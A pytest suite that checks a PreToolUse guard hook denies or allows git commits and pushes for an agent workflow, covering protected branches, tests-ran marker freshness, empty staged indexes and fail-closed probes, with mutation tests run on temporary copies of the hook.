#!/usr/bin/env -S uv run --script
# /// script
# requires-python = ">=3.11"
# dependencies = ["pytest"]
# ///
"""Exercise the PreToolUse guard's deny/allow paths via the real stdin/stdout
hook contract (run the hook as a subprocess, feed JSON on stdin)."""

import ast
import importlib.util
import json
import os
import re
import shutil
import subprocess
import sys
from pathlib import Path
from typing import NamedTuple

import pytest

try:
    import resource
except ImportError:
    resource = None

HOOK = Path(__file__).resolve().parents[1] / "hooks" / "guard_pretooluse.py"

# git env vars that, if inherited from the host (e.g. a git hook context), would
# point every `git` invocation below at the live repo instead of the temp repos
# these tests create — making the fixtures depend on the runner's git state.
_GIT_ENV_VARS = (
    "GIT_DIR",
    "GIT_WORK_TREE",
    "GIT_INDEX_FILE",
    "GIT_COMMON_DIR",
    "GIT_OBJECT_DIRECTORY",
    "GIT_ALTERNATE_OBJECT_DIRECTORIES",
    "GIT_CEILING_DIRECTORIES",
)


@pytest.fixture(autouse=True)
def _hermetic_git_env(monkeypatch):
    """Scrub inherited GIT_* env so git runs against the temp repos, not the host."""
    for var in _GIT_ENV_VARS:
        monkeypatch.delenv(var, raising=False)
    monkeypatch.setenv("GIT_CEILING_DIRECTORIES", "/")
    # Same reasoning for the test-artifacts root: a runner that happens to have
    # it exported would silently arm the staged-acceptance-test check in tests
    # that exist to prove the unset behavior.
    monkeypatch.delenv("ULTRACODE_TEST_ARTIFACTS", raising=False)


def _git(repo: Path, *args: str) -> None:
    subprocess.run(["git", *args], cwd=repo, check=True, capture_output=True)


def _init_repo(repo: Path, branch: str) -> None:
    _git(repo, "init", "-q")
    _git(repo, "config", "user.email", "t@t")
    _git(repo, "config", "user.name", "t")
    _git(repo, "checkout", "-q", "-b", branch)
    (repo / "f.txt").write_text("x")
    _git(repo, "add", "-A")
    _git(repo, "commit", "-q", "-m", "init")


def _hook_proc(
    hook_path: Path, event: dict, cwd: Path, env_extra: dict | None = None
) -> subprocess.CompletedProcess:
    """Run ANY copy of the hook through the real stdin/stdout contract.

    Same runner the shipped hook goes through, so a patched copy under tmp_path
    is exercised exactly like the original instead of via a lookalike harness.
    Returns the raw process so callers that care about the stderr channel (as
    distinct from the stdout decision channel) can inspect both.
    """
    env = {**os.environ, **(env_extra or {})}
    return subprocess.run(
        [sys.executable, str(hook_path)],
        input=json.dumps(event),
        cwd=cwd,
        capture_output=True,
        text=True,
        env=env,
    )


def _run_mutant_hook(
    hook_path: Path, event: dict, cwd: Path, env_extra: dict | None = None
) -> tuple[int, dict | None]:
    proc = _hook_proc(hook_path, event, cwd, env_extra)
    out = None
    if proc.stdout.strip():
        out = json.loads(proc.stdout)
    return proc.returncode, out


def _run_hook(event: dict, cwd: Path, env_extra: dict | None = None) -> tuple[int, dict | None]:
    return _run_mutant_hook(HOOK, event, cwd, env_extra)


def _commit_event(cwd: Path, command: str = "git commit -m wip") -> dict:
    """A commit event. The default is the PLAIN commit form: staging is now a
    prior, separate tool call, so a chained `git add … && git commit` has staged
    nothing by the time the guard pre-evaluates this command string."""
    return {
        "hook_event_name": "PreToolUse",
        "tool_name": "Bash",
        "tool_input": {"command": command},
        "cwd": str(cwd),
    }


def _reason(out: dict | None) -> str:
    assert out is not None, "expected a decision on stdout"
    return out["hookSpecificOutput"]["permissionDecisionReason"]


def test_protected_branch_denies_commit(tmp_path: Path) -> None:
    repo = tmp_path / "repo"
    repo.mkdir()
    _init_repo(repo, "main")

    # chained form on purpose: the protected-branch clause must still see the
    # `commit` verb inside a compound command (see _git_writes' segment split).
    code, out = _run_hook(_commit_event(repo, "git add -A && git commit -m wip"), repo)

    assert code == 2  # defensive exit-code-2-blocks fallback
    assert out is not None
    decision = out["hookSpecificOutput"]
    assert decision["hookEventName"] == "PreToolUse"
    assert decision["permissionDecision"] == "deny"
    assert "Protected-branch" in decision["permissionDecisionReason"]


def test_protected_branch_denies_push(tmp_path: Path) -> None:
    repo = tmp_path / "repo"
    repo.mkdir()
    _init_repo(repo, "master")
    event = {
        "hook_event_name": "PreToolUse",
        "tool_name": "Bash",
        "tool_input": {"command": "git push origin master"},
        "cwd": str(repo),
    }

    code, out = _run_hook(event, repo)

    assert code == 2
    assert out["hookSpecificOutput"]["permissionDecision"] == "deny"


def _init_unborn_repo(repo: Path, branch: str) -> None:
    """A fresh `git init` on `branch` with nothing committed: an unborn HEAD."""
    _git(repo, "init", "-q")
    _git(repo, "symbolic-ref", "HEAD", f"refs/heads/{branch}")
    (repo / "f.txt").write_text("x")
    _git(repo, "add", "-A")


def test_unborn_protected_branch_denies_commit(tmp_path: Path) -> None:
    # rev-parse cannot resolve an unborn HEAD and prints the literal `HEAD`,
    # which matched no protected name and let this commit through: the branch
    # has to come from the symbolic ref instead.
    repo = tmp_path / "repo"
    repo.mkdir()
    _init_unborn_repo(repo, "main")

    code, out = _run_hook(_commit_event(repo), repo)

    assert code == 2
    assert "Protected-branch" in _reason(out)
    assert "'main'" in _reason(out)


def test_unborn_epic_branch_reaches_the_tests_ran_clause(tmp_path: Path) -> None:
    # The same unborn read on a non-protected branch must not invent a
    # protected-branch denial: the commit is refused by the next clause.
    repo = tmp_path / "repo"
    repo.mkdir()
    _init_unborn_repo(repo, "ultracode/epic-42")
    impl = repo / "impl"
    impl.mkdir()
    (impl / ".current-story").write_text("STORY-1")

    code, out = _run_hook(_commit_event(repo), repo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)})

    assert code == 2
    assert "Protected-branch" not in _reason(out)
    assert "Tests-ran guard" in _reason(out)


def test_custom_protected_branches_env(tmp_path: Path) -> None:
    repo = tmp_path / "repo"
    repo.mkdir()
    _init_repo(repo, "release")  # not in the default protected set

    code, out = _run_hook(
        _commit_event(repo), repo, {"ULTRACODE_PROTECTED_BRANCHES": "release,trunk"}
    )

    assert code == 2
    assert "Protected-branch" in out["hookSpecificOutput"]["permissionDecisionReason"]


def test_epic_branch_commit_denied_without_tests_marker(tmp_path: Path) -> None:
    repo = tmp_path / "repo"
    repo.mkdir()
    _init_repo(repo, "ultracode/epic-42")
    impl = repo / "impl"
    impl.mkdir()
    (impl / ".current-story").write_text("STORY-1")

    code, out = _run_hook(
        _commit_event(repo),
        repo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl)},
    )

    assert code == 2  # off a protected branch, but no tests-ran marker
    reason = out["hookSpecificOutput"]["permissionDecisionReason"]
    assert "Tests-ran guard" in reason
    assert "STORY-1" in reason


# --- A remediation commit with no current story (issue #270) ----------------
#
# Preflight step 2 commits its remediations with `scripts/remediation_commit.py`
# (references/preflight.md, "The remediation commit"), a kernel call the guard
# lets through while the hooks stay armed. The same commit in words of the
# session's own is refused while no story is current, whoever armed the hooks,
# even when only a run-folder file is staged. These pins hold the guard to that
# refusal, so no exemption for preflight's commits can take the script's place.

_RUN_FOLDER_FILE = "_bmad-output/implementation-artifacts/.decision-log.md"
_RUN_ENV = (
    "ULTRACODE_STORY_ID",
    "ULTRACODE_IMPL_ARTIFACTS",
    "ULTRACODE_PROTECTED_BRANCHES",
    "ULTRACODE_EPIC_BRANCH_PREFIX",
    "ULTRACODE_MAX_TURNS",
)
_ARMED_BY = ("this run's step 5", "a hand edit")
_UNPROTECTED_BRANCHES = ("ultracode/epic-61", "feature/sample-work")


def _remediation_commit_project(tmp_path: Path, branch: str) -> Path:
    """A fresh run's project on `branch` with no `.current-story`, and only the
    decision log preflight writes in the run folder staged."""
    repo = tmp_path / "repo"
    repo.mkdir()
    _init_repo(repo, branch)
    log = repo / _RUN_FOLDER_FILE
    log.parent.mkdir(parents=True)
    log.write_text("- preflight: a remediation this pass logged\n")
    _git(repo, "add", _RUN_FOLDER_FILE)
    return repo


def _armed_env(repo: Path, armed_by: str) -> dict[str, str]:
    """The env the guard's command carries. Step 5 injects this run's values;
    a hand edit may name the script alone, and the guard then falls back to its
    defaults and to the run folder under the event's cwd."""
    if armed_by == "a hand edit":
        return {}
    return {
        "ULTRACODE_IMPL_ARTIFACTS": str(repo / "_bmad-output" / "implementation-artifacts"),
        "ULTRACODE_PROTECTED_BRANCHES": "main,master",
        "ULTRACODE_EPIC_BRANCH_PREFIX": "ultracode/epic-",
        "ULTRACODE_TEST_ARTIFACTS": str(repo / "_bmad-output" / "test-artifacts"),
    }


def _refuses_with_no_story(code: int, out: dict | None) -> bool:
    if code != 2 or out is None:
        return False
    decision = out["hookSpecificOutput"]
    reason = decision["permissionDecisionReason"]
    return (
        decision["permissionDecision"] == "deny"
        and reason.startswith("Tests-ran guard: refusing")
        and "current story (unknown)" in reason
    )


@pytest.mark.parametrize("branch", _UNPROTECTED_BRANCHES)
@pytest.mark.parametrize("armed_by", _ARMED_BY)
def test_a_remediation_commit_with_no_story_is_refused_whoever_armed(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, armed_by: str, branch: str
) -> None:
    for var in _RUN_ENV:
        monkeypatch.delenv(var, raising=False)
    repo = _remediation_commit_project(tmp_path, branch)
    staged = subprocess.run(
        ["git", "diff", "--cached", "--name-only"], cwd=repo, check=True, capture_output=True, text=True
    ).stdout
    assert staged == _RUN_FOLDER_FILE + "\n"
    assert not (repo / "_bmad-output" / "implementation-artifacts" / ".current-story").exists()

    code, out = _run_hook(_commit_event(repo, "git commit -m 'chore: preflight remediation'"), repo,
                          _armed_env(repo, armed_by))

    assert _refuses_with_no_story(code, out), out


_RUN_FOLDER_EXEMPTION = (
    "        if story is None and impl is not None:\n"
    "            _top = subprocess.run(['git', 'rev-parse', '--show-toplevel'], cwd=cwd or None,\n"
    "                                  capture_output=True, text=True).stdout.strip()\n"
    "            _names = [n for n in subprocess.run(['git', 'diff', '--cached', '--name-only', '-z'],\n"
    "                                                cwd=cwd or None, capture_output=True,\n"
    "                                                text=True).stdout.split('\\0') if n]\n"
    "            if _names and all(Path(_top, n).resolve().is_relative_to(impl.resolve()) for n in _names):\n"
    "                _allow()\n"
)


@pytest.mark.parametrize("branch", _UNPROTECTED_BRANCHES)
@pytest.mark.parametrize("armed_by", _ARMED_BY)
def test_the_no_story_pin_rejects_a_guard_that_exempts_the_run_folder(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, armed_by: str, branch: str
) -> None:
    """Twin: a run-folder exemption of the kind issue #270 suggested, a guard
    that lets a commit through with no story set when every staged path sits
    in the implementation-artifacts folder, must fail the pin above."""
    for var in _RUN_ENV:
        monkeypatch.delenv(var, raising=False)
    source = HOOK.read_text(encoding="utf-8")
    anchor = "        if marker is None or baseline is None or not marker.is_file():\n"
    assert source.count(anchor) == 1
    mutant = tmp_path / "guard_pretooluse.py"
    mutant.write_text(source.replace(anchor, _RUN_FOLDER_EXEMPTION + anchor), encoding="utf-8")
    repo = _remediation_commit_project(tmp_path, branch)
    event = _commit_event(repo, "git commit -m 'chore: preflight remediation'")

    # The mutant lets the call through, so the check below is not vacuous.
    code, out = _run_mutant_hook(mutant, event, repo, _armed_env(repo, armed_by))
    assert (code, out) == (0, None)
    assert not _refuses_with_no_story(code, out)
    # Control: with a source file staged beside the log, the mutant still refuses,
    # so what it adds is the run-folder exemption and nothing wider.
    (repo / "f.txt").write_text("y")
    _git(repo, "add", "f.txt")
    assert _refuses_with_no_story(*_run_mutant_hook(mutant, event, repo, _armed_env(repo, armed_by)))


# The SHA the story recorded before any implementation, and a different one
# standing in for "this marker was written against an earlier code state".
_BASELINE_SHA = "4f1c0d3a9b6e2f8d5c7a1b0e3d9f6a2c8b4e7d10"
_STALE_SHA = "9a3e5c17b028d4f6e91c73a508b2d6f4c1e97a35"


def _write_story_markers(
    impl: Path, *, marker_sha: str | None, baseline_sha: str | None
) -> None:
    """The pair the commit clauses read: the tests-ran marker and the baseline.

    `marker_sha` None writes a marker with NO `baseline=` line (the shape every
    marker had before the freshness clause existed); `baseline_sha` None writes
    no baseline file at all.
    """
    lines = ["story=STORY-1"]
    if marker_sha is not None:
        lines.append(f"baseline={marker_sha}")
    lines.append("suite=ok")
    (impl / ".tests-ran-STORY-1").write_text("\n".join(lines) + "\n")
    if baseline_sha is not None:
        (impl / ".baseline-STORY-1").write_text(baseline_sha + "\n")


def _green_story_repo(
    tmp_path: Path,
    *,
    stage: bool,
    marker_sha: str | None = _BASELINE_SHA,
    baseline_sha: str | None = _BASELINE_SHA,
) -> tuple[Path, Path]:
    """A repo on the epic branch with a tests-ran marker naming the story's
    recorded baseline, optionally with work staged by a prior separate call
    (both of which the guard now requires to commit)."""
    repo = tmp_path / "repo"
    repo.mkdir(parents=True)
    _init_repo(repo, "ultracode/epic-42")
    impl = repo / "impl"
    impl.mkdir()
    (impl / ".current-story").write_text("STORY-1")
    _write_story_markers(impl, marker_sha=marker_sha, baseline_sha=baseline_sha)
    if stage:
        (repo / "story.txt").write_text("story work")
        _git(repo, "add", "-A")
    return repo, impl


def test_epic_branch_commit_allowed_with_tests_marker(tmp_path: Path) -> None:
    # Staging happens in its own prior call, then the commit is a second call.
    repo, impl = _green_story_repo(tmp_path, stage=True)

    code, out = _run_hook(
        _commit_event(repo),
        repo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl)},
    )

    assert code == 0  # green story boundary: allow, no decision JSON
    assert out is None


def test_a_marker_with_a_sweep_line_still_allows_the_commit(tmp_path: Path) -> None:
    # #241: the gate's marker after a scoped backfill sweep keeps its copied
    # `baseline=` line and adds `scope=full` and a `sweep=` line; the guard
    # reads only the baseline, so the backfill commit goes through.
    repo, impl = _green_story_repo(tmp_path, stage=True)
    marker = impl / ".tests-ran-STORY-1"
    marker.write_text(
        marker.read_text() + "scope=full\nsweep=sweep-step5-1a2b3c4.log+sweep-backfill-1a2b3c4.log\n"
    )

    code, out = _run_hook(
        _commit_event(repo),
        repo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl)},
    )

    assert code == 0
    assert out is None


def test_blank_story_id_env_falls_through_to_the_marker(tmp_path: Path) -> None:
    # A whitespace-only ULTRACODE_STORY_ID is unset, as the Stop hook reads it, so
    # the guard finds STORY-1 from .current-story and lets the green commit through
    # instead of denying it for a story named "".
    repo, impl = _green_story_repo(tmp_path, stage=True)

    code, out = _run_hook(
        _commit_event(repo),
        repo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl), "ULTRACODE_STORY_ID": "   "},
    )

    assert code == 0
    assert out is None


def test_padded_story_id_env_is_trimmed(tmp_path: Path) -> None:
    # A real id with stray whitespace still names its story, not the marker's.
    repo, impl = _green_story_repo(tmp_path, stage=True)
    (impl / ".current-story").write_text("OTHER-9")

    code, out = _run_hook(
        _commit_event(repo),
        repo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl), "ULTRACODE_STORY_ID": " STORY-1 "},
    )

    assert code == 0
    assert out is None


def test_epic_branch_commit_allowed_with_nonempty_staged_index(tmp_path: Path) -> None:
    repo, impl = _green_story_repo(tmp_path, stage=True)

    code, out = _run_hook(
        _commit_event(repo),
        repo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl)},
    )

    assert code == 0  # something is staged: the commit captures real work
    assert out is None


def test_empty_staged_index_denied(tmp_path: Path) -> None:
    # Clean tree: nothing was staged, so this commit would capture no work.
    repo, impl = _green_story_repo(tmp_path, stage=False)

    code, out = _run_hook(
        _commit_event(repo),
        repo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl)},
    )

    assert code == 2
    assert out is not None
    assert out["hookSpecificOutput"]["permissionDecision"] == "deny"


def test_empty_index_deny_message_names_clause_and_recovery(tmp_path: Path) -> None:
    repo, impl = _green_story_repo(tmp_path, stage=False)

    _, out = _run_hook(
        _commit_event(repo),
        repo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl)},
    )

    reason = out["hookSpecificOutput"]["permissionDecisionReason"]
    assert "Empty-index guard" in reason  # names the failing clause
    assert "staged index is empty" in reason
    # and all three recovery facts an agent needs to get itself unstuck
    assert "SEPARATE tool call" in reason and "git add" in reason
    assert "git commit -a" in reason
    assert "commit-time pathspecs" in reason
    assert "unsupported" in reason


def test_staged_index_probe_failure_denies_commit(tmp_path: Path) -> None:
    # The hook points at a directory that is not a git repo at all, so the
    # staged-index probe exits 128 (it does NOT raise) and cannot answer.
    nonrepo = tmp_path / "nonrepo"
    nonrepo.mkdir()
    impl = tmp_path / "impl"
    impl.mkdir()
    (impl / ".current-story").write_text("STORY-1")
    # A fresh marker, so the deny below is unambiguously the index probe.
    _write_story_markers(impl, marker_sha=_BASELINE_SHA, baseline_sha=_BASELINE_SHA)

    code, out = _run_hook(
        _commit_event(nonrepo),
        nonrepo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl)},
    )

    assert code == 2  # cannot inspect the index -> fail closed
    assert out["hookSpecificOutput"]["permissionDecision"] == "deny"
    assert "Empty-index guard" in out["hookSpecificOutput"]["permissionDecisionReason"]


def test_staged_index_probe_missing_git_binary_denies_commit(tmp_path: Path) -> None:
    # PATH carries no git, so the probe raises instead of returning. Work IS
    # staged here: the deny must come from the unanswerable probe, not from a
    # genuinely empty index.
    repo, impl = _green_story_repo(tmp_path, stage=True)
    empty_bin = tmp_path / "empty-bin"
    empty_bin.mkdir()

    code, out = _run_hook(
        _commit_event(repo),
        repo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl), "PATH": str(empty_bin)},
    )

    assert code == 2  # probe raised -> fail closed
    assert out["hookSpecificOutput"]["permissionDecision"] == "deny"
    assert "Empty-index guard" in out["hookSpecificOutput"]["permissionDecisionReason"]


# ---------------------------------------------------------------------------
# Marker freshness: the tests-ran marker must name the story's own baseline.
#
# A bare existence check accepts a marker replayed from an earlier code state.
# The marker therefore carries a `baseline=<sha>` line and the guard requires it
# to equal the SHA the story recorded, character for character. Both values are
# read off disk; neither is recomputed from git, which is what lets a story that
# commits more than once stay valid once HEAD has moved past its baseline.
#
# Every test in this section stages real work, so a deny can never be the
# empty-index clause firing first, and asserts on the deny MESSAGE, not only on
# the exit code.
# ---------------------------------------------------------------------------


def test_marker_with_matching_baseline_allows_commit(tmp_path: Path) -> None:
    repo, impl = _green_story_repo(tmp_path, stage=True)
    # The fixture property the twins below depend on, asserted rather than assumed.
    assert f"baseline={_BASELINE_SHA}" in (impl / ".tests-ran-STORY-1").read_text()
    assert (impl / ".baseline-STORY-1").read_text().strip() == _BASELINE_SHA

    code, out = _run_hook(
        _commit_event(repo), repo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    )

    assert code == 0, "the marker names this story's baseline: a green boundary"
    assert out is None


def test_stale_marker_baseline_denies_commit(tmp_path: Path) -> None:
    # The marker was written when the story sat at an earlier commit, then
    # replayed to satisfy a later one.
    repo, impl = _green_story_repo(tmp_path, stage=True, marker_sha=_STALE_SHA)

    code, out = _run_hook(
        _commit_event(repo), repo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    )

    assert code == 2
    assert out["hookSpecificOutput"]["permissionDecision"] == "deny"
    reason = _reason(out)
    assert "Marker-freshness guard" in reason  # names the failing clause...
    assert "Empty-index guard" not in reason  # ...and not a sibling one
    assert str(impl / ".tests-ran-STORY-1") in reason  # both files it compared
    assert str(impl / ".baseline-STORY-1") in reason
    assert _STALE_SHA in reason and _BASELINE_SHA in reason  # and both values
    # the recovery: re-run to green, then rewrite the marker
    assert "Re-run the story's test/lint/build to green" in reason
    assert "rewrite" in reason and "copied verbatim" in reason


def test_marker_without_baseline_line_denies_commit(tmp_path: Path) -> None:
    # The pre-freshness marker shape. There is deliberately no inert path here:
    # a marker that cannot be tied to a baseline is the replayed marker case.
    repo, impl = _green_story_repo(tmp_path, stage=True, marker_sha=None)
    assert "baseline=" not in (impl / ".tests-ran-STORY-1").read_text()

    code, out = _run_hook(
        _commit_event(repo), repo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    )

    assert code == 2
    assert out["hookSpecificOutput"]["permissionDecision"] == "deny"
    reason = _reason(out)
    assert "Marker-freshness guard" in reason
    assert "no `baseline=<sha>` line" in reason
    assert str(impl / ".baseline-STORY-1") in reason


def test_unreadable_baseline_file_denies_commit(tmp_path: Path) -> None:
    # Absent baseline first: the marker is well-formed, so the deny can only be
    # the unreadable baseline.
    repo, impl = _green_story_repo(tmp_path, stage=True, baseline_sha=None)
    assert not (impl / ".baseline-STORY-1").exists()

    code, out = _run_hook(
        _commit_event(repo), repo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    )

    assert code == 2
    assert out["hookSpecificOutput"]["permissionDecision"] == "deny"
    reason = _reason(out)
    assert "Marker-freshness guard" in reason
    assert "missing or unreadable" in reason
    assert str(impl / ".tests-ran-STORY-1") in reason

    # Second unreadable shape, exercised only where file modes actually bite
    # (a root runner ignores them, and a conditional beats a silent skip).
    baseline = impl / ".baseline-STORY-1"
    baseline.write_text(_BASELINE_SHA + "\n")
    baseline.chmod(0o000)
    if not os.access(baseline, os.R_OK):
        code, out = _run_hook(
            _commit_event(repo), repo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
        )
        assert code == 2
        assert "missing or unreadable" in _reason(out)
    baseline.chmod(0o644)

    # Control: made readable again, the same fixture is allowed. Without it the
    # pair would pass even if the clause denied unconditionally.
    code, out = _run_hook(
        _commit_event(repo), repo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    )
    assert code == 0
    assert out is None


def test_marker_baseline_survives_head_move_on_multi_commit_story(
    tmp_path: Path,
) -> None:
    """A story that commits twice keeps the SHA it started from.

    The comparison SHA is READ from the baseline file, never recomputed, so the
    story's second commit is judged against where it started rather than
    against the HEAD its own first commit created.
    """
    repo, impl = _green_story_repo(tmp_path, stage=True)
    head_before = subprocess.run(
        ["git", "rev-parse", "HEAD"], cwd=repo, capture_output=True, text=True
    ).stdout.strip()

    # The story's first commit lands, so HEAD walks off the recorded baseline.
    _git(repo, "commit", "-q", "-m", "story work, part one")
    head_after = subprocess.run(
        ["git", "rev-parse", "HEAD"], cwd=repo, capture_output=True, text=True
    ).stdout.strip()
    assert head_after != head_before, "HEAD must actually have moved"
    assert head_after != _BASELINE_SHA

    # More work, staged in its own prior call. The marker is NOT rewritten.
    (repo / "story2.txt").write_text("story work, part two")
    _git(repo, "add", "story2.txt")

    code, out = _run_hook(
        _commit_event(repo), repo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    )

    assert code == 0, "the second commit of a multi-commit story stays allowed"
    assert out is None


def test_stale_marker_denies_with_no_atdd_checklist_present(tmp_path: Path) -> None:
    """The freshness clause is not scoped to the production profile.

    The guard reads no profile, so "no atdd-checklist on disk" IS the lighter
    profile as the guard can observe it. A stale marker must still deny there,
    which is what keeps this module's own runs inside the net.
    """
    repo, impl = _green_story_repo(tmp_path, stage=True, marker_sha=_STALE_SHA)
    tests_root = repo / "test-artifacts"
    tests_root.mkdir()
    assert not (tests_root / "atdd-checklist-STORY-1.md").exists()
    assert not any(impl.glob("atdd-checklist-*"))

    code, out = _run_hook(
        _commit_event(repo),
        repo,
        {
            "ULTRACODE_IMPL_ARTIFACTS": str(impl),
            "ULTRACODE_TEST_ARTIFACTS": str(tests_root),
        },
    )

    assert code == 2
    assert out["hookSpecificOutput"]["permissionDecision"] == "deny"
    assert "Marker-freshness guard" in _reason(out)


# ---------------------------------------------------------------------------
# Executed mutants of the guard itself.
#
# Each writes a patched COPY of the hook under tmp_path (never the shipped
# file, which is live) and runs it through the same stdin/stdout contract. Each
# mutation must red exactly the assertion(s) it belongs to and leave the others
# green — that isolation is what makes the corresponding check load-bearing
# rather than a shared alarm.
# ---------------------------------------------------------------------------

_PROBE_EXCEPT_BRANCH = (
    "    except (OSError, subprocess.SubprocessError):\n"
    "        return False  # git missing, timeout, ...: cannot answer -> fail closed"
)
_PROBE_EXIT_CODE_BRANCHES = (
    "    if out.returncode == 0:\n"
    "        return False  # nothing staged\n"
    "    if out.returncode == 1:\n"
    "        return True  # something staged\n"
    "    return False  # any other exit code is a probe failure -> fail closed"
)
_EMPTY_INDEX_CALL_SITE = "        if not _staged_index_nonempty(cwd):\n"


def _hook_source() -> str:
    return HOOK.read_text(encoding="utf-8")


def _write_mutant(tmp_path: Path, name: str, old: str, new: str) -> Path:
    """Copy the shipped hook, apply one textual mutation, return the copy."""
    src = _hook_source()
    assert old in src, f"mutation anchor drifted out of the hook: {name}"
    path = tmp_path / f"mutant_{name}.py"
    path.write_text(src.replace(old, new, 1), encoding="utf-8")
    return path


def _empty_index_clause(src: str) -> str:
    """The empty-index clause plus its call site, exactly as it sits in main()."""
    start = src.index(_EMPTY_INDEX_CALL_SITE)
    end = src.index("\n    _allow()", start)
    return src[start:end + 1]


def test_mutant_without_empty_index_clause_allows_empty_commit(tmp_path: Path) -> None:
    """Twin: with the clause deleted, the empty-index commit is ALLOWED.

    The ALLOW is the point — if the deny survived the clause's removal, the
    clause would not be what produces it and the deny test would prove nothing.
    """
    clause = _empty_index_clause(_hook_source())
    mutant = _write_mutant(tmp_path, "no_clause", clause, "")
    repo, impl = _green_story_repo(tmp_path, stage=False)

    code, out = _run_mutant_hook(
        mutant, _commit_event(repo), repo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    )

    assert code == 0
    assert out is None


def test_mutant_unconditional_deny_reds_nonempty_index_commit(tmp_path: Path) -> None:
    """Twin: deny every commit that reaches the clause, whatever is staged.

    Only the allow-path assertion reds; every deny assertion still passes,
    which is exactly why the allow path is load-bearing and not a restatement
    of the deny. (Inverting the exit-code test instead would ALLOW the empty
    index and red the deny too, isolating nothing.)
    """
    mutant = _write_mutant(
        tmp_path, "always_deny", _EMPTY_INDEX_CALL_SITE, "        if True:\n"
    )
    staged_repo, staged_impl = _green_story_repo(tmp_path / "a", stage=True)
    code, _ = _run_mutant_hook(
        mutant, _commit_event(staged_repo), staged_repo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(staged_impl)},
    )
    assert code == 2, "the allow-path assertion must red under an unconditional deny"

    clean_repo, clean_impl = _green_story_repo(tmp_path / "b", stage=False)
    code, _ = _run_mutant_hook(
        mutant, _commit_event(clean_repo), clean_repo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(clean_impl)},
    )
    assert code == 2, "the empty-index deny assertion stays green"

    nonrepo = tmp_path / "nonrepo"
    nonrepo.mkdir()
    code, _ = _run_mutant_hook(
        mutant, _commit_event(nonrepo), nonrepo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(clean_impl)},
    )
    assert code == 2, "the exit-128 probe-failure assertion stays green"

    empty_bin = tmp_path / "empty-bin"
    empty_bin.mkdir()
    code, _ = _run_mutant_hook(
        mutant, _commit_event(staged_repo), staged_repo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(staged_impl), "PATH": str(empty_bin)},
    )
    assert code == 2, "the raising-probe assertion stays green"


def test_mutant_probe_exception_fails_open_passes_the_empty_index_check(tmp_path: Path) -> None:
    """Twin (exception half): the except branch reports "something is staged",
    the fail-OPEN shape _current_branch uses, so the mutant lets the commit
    past the empty-index check, where the intent-to-add check (#217), which
    fails closed on its own, refuses it. Only the raising-probe assertion
    reds; the exit-128 one does not, because a non-repo cwd returns 128 without
    ever entering the except branch."""
    mutant = _write_mutant(
        tmp_path,
        "except_open",
        _PROBE_EXCEPT_BRANCH,
        "    except (OSError, subprocess.SubprocessError):\n        return True",
    )
    repo, impl = _green_story_repo(tmp_path, stage=True)
    empty_bin = tmp_path / "empty-bin"
    empty_bin.mkdir()

    code, out = _run_mutant_hook(
        mutant, _commit_event(repo), repo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl), "PATH": str(empty_bin)},
    )
    # The raising-probe assertion reds: the empty-index check lets the commit
    # past. The intent-to-add probe behind it (#217) fails closed on its own,
    # so the commit is still refused, by that check instead.
    assert code == 2
    assert "Empty-index guard" not in _reason(out), (
        "the raising-probe assertion must red under a fail-open except"
    )
    assert _reason(out).startswith("Intent-to-add guard: refusing")

    # ... while the exit-128 path never reaches the except branch and still denies.
    nonrepo = tmp_path / "nonrepo"
    nonrepo.mkdir()
    code, _ = _run_mutant_hook(
        mutant, _commit_event(nonrepo), nonrepo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    )
    assert code == 2, "the exit-128 assertion stays green: no exception is raised there"

    # and the plain allow/deny pair is untouched
    clean_repo, clean_impl = _green_story_repo(tmp_path / "b", stage=False)
    code, _ = _run_mutant_hook(
        mutant, _commit_event(clean_repo), clean_repo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(clean_impl)},
    )
    assert code == 2, "the empty-index deny assertion stays green"
    code, _ = _run_mutant_hook(
        mutant, _commit_event(repo), repo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    )
    assert code == 0, "the allow-path assertion stays green"


def test_mutant_probe_unknown_exit_code_fails_open_passes_the_empty_index_check(tmp_path: Path) -> None:
    """Twin (exit-code half): read "anything not 0" as staged, so the mutant
    lets an exit-128 commit past the empty-index check, where the
    intent-to-add check (#217), which fails closed on its own, refuses it.
    Only the exit-128 assertion reds; the raising-probe one
    stays green (the except branch is untouched), as do the plain allow (exit 1)
    and deny (exit 0) paths. That is what makes this an independent proof of the
    exit-code obligation rather than a second copy of the exception twin."""
    mutant = _write_mutant(
        tmp_path,
        "exitcode_open",
        _PROBE_EXIT_CODE_BRANCHES,
        "    return out.returncode != 0",
    )
    repo, impl = _green_story_repo(tmp_path, stage=True)
    nonrepo = tmp_path / "nonrepo"
    nonrepo.mkdir()

    code, out = _run_mutant_hook(
        mutant, _commit_event(nonrepo), nonrepo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    )
    # The exit-128 assertion reds: the empty-index check reads 128 as staged
    # work. The intent-to-add probe behind it (#217) fails closed on the same
    # repository, so that check refuses the commit instead.
    assert code == 2
    assert "Empty-index guard" not in _reason(out), (
        "the exit-128 assertion must red when 128 is read as staged"
    )
